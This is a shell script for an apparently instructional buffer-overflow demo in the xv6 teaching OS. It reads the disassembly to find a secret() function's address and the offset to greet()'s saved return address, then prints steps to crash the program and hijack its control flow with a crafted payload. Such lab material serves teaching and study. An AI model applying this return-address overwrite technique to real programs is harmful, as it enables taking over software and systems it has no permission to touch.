#!/bin/sh
# Prints OFFSET and ADDR for the overflow demo from the disassembly.
# Run from the xv6 root after `make qemu`:   sh user-rust/overflow-nums.sh
# Portable: uses only grep/sed/shell arithmetic (no gawk extensions).
set -e
ASM=user/overflow.asm
[ -f "$ASM" ] || { echo "no $ASM; run 'make qemu' first"; exit 1; }

# secret()'s address: the hex at the start of its label line.
AHEX=$(grep -E '<secret>:' "$ASM" | head -1 | sed -E 's/ .*//')
ADDR="0x${AHEX}"

# Isolate greet()'s body (from its label to its first 'ret').
G=$(sed -n '/<greet>:/,/[[:space:]]ret[[:space:]]*$/p' "$ASM")
# Pull the signed integer that follows a fixed prefix, ignoring digits that
# appear inside register names like a1/s0.
FRAME=$(printf '%s\n' "$G" | grep -oE 'addi[[:space:]]+sp,sp,-?[0-9]+' | head -1 | sed -E 's/.*sp,sp,//')
RASLOT=$(printf '%s\n' "$G" | grep -oE 'sd[[:space:]]+ra,-?[0-9]+\(sp\)' | head -1 | sed -E 's/.*ra,//; s/\(sp\)//')
NOFF=$(printf '%s\n' "$G" | grep -oE 'addi[[:space:]]+a1,s0,-?[0-9]+' | head -1 | sed -E 's/.*s0,//')

# name is at sp + (|FRAME| + NOFF); ra is at sp + RASLOT.
FRAME_ABS=${FRAME#-}
NAME_SP=$((FRAME_ABS + NOFF))
OFFSET=$((RASLOT - NAME_SP))

echo "secret() ADDR = $ADDR"
echo "frame=$FRAME_ABS  ra@sp+$RASLOT  name@sp+$NAME_SP  ->  OFFSET = $OFFSET"
echo
echo "crash:   run 'overflow', type $((OFFSET + 8)) A's  (sepc should be 0x4141...)"
echo "hijack:  mkpayload $OFFSET $ADDR > p  &&  overflow p"
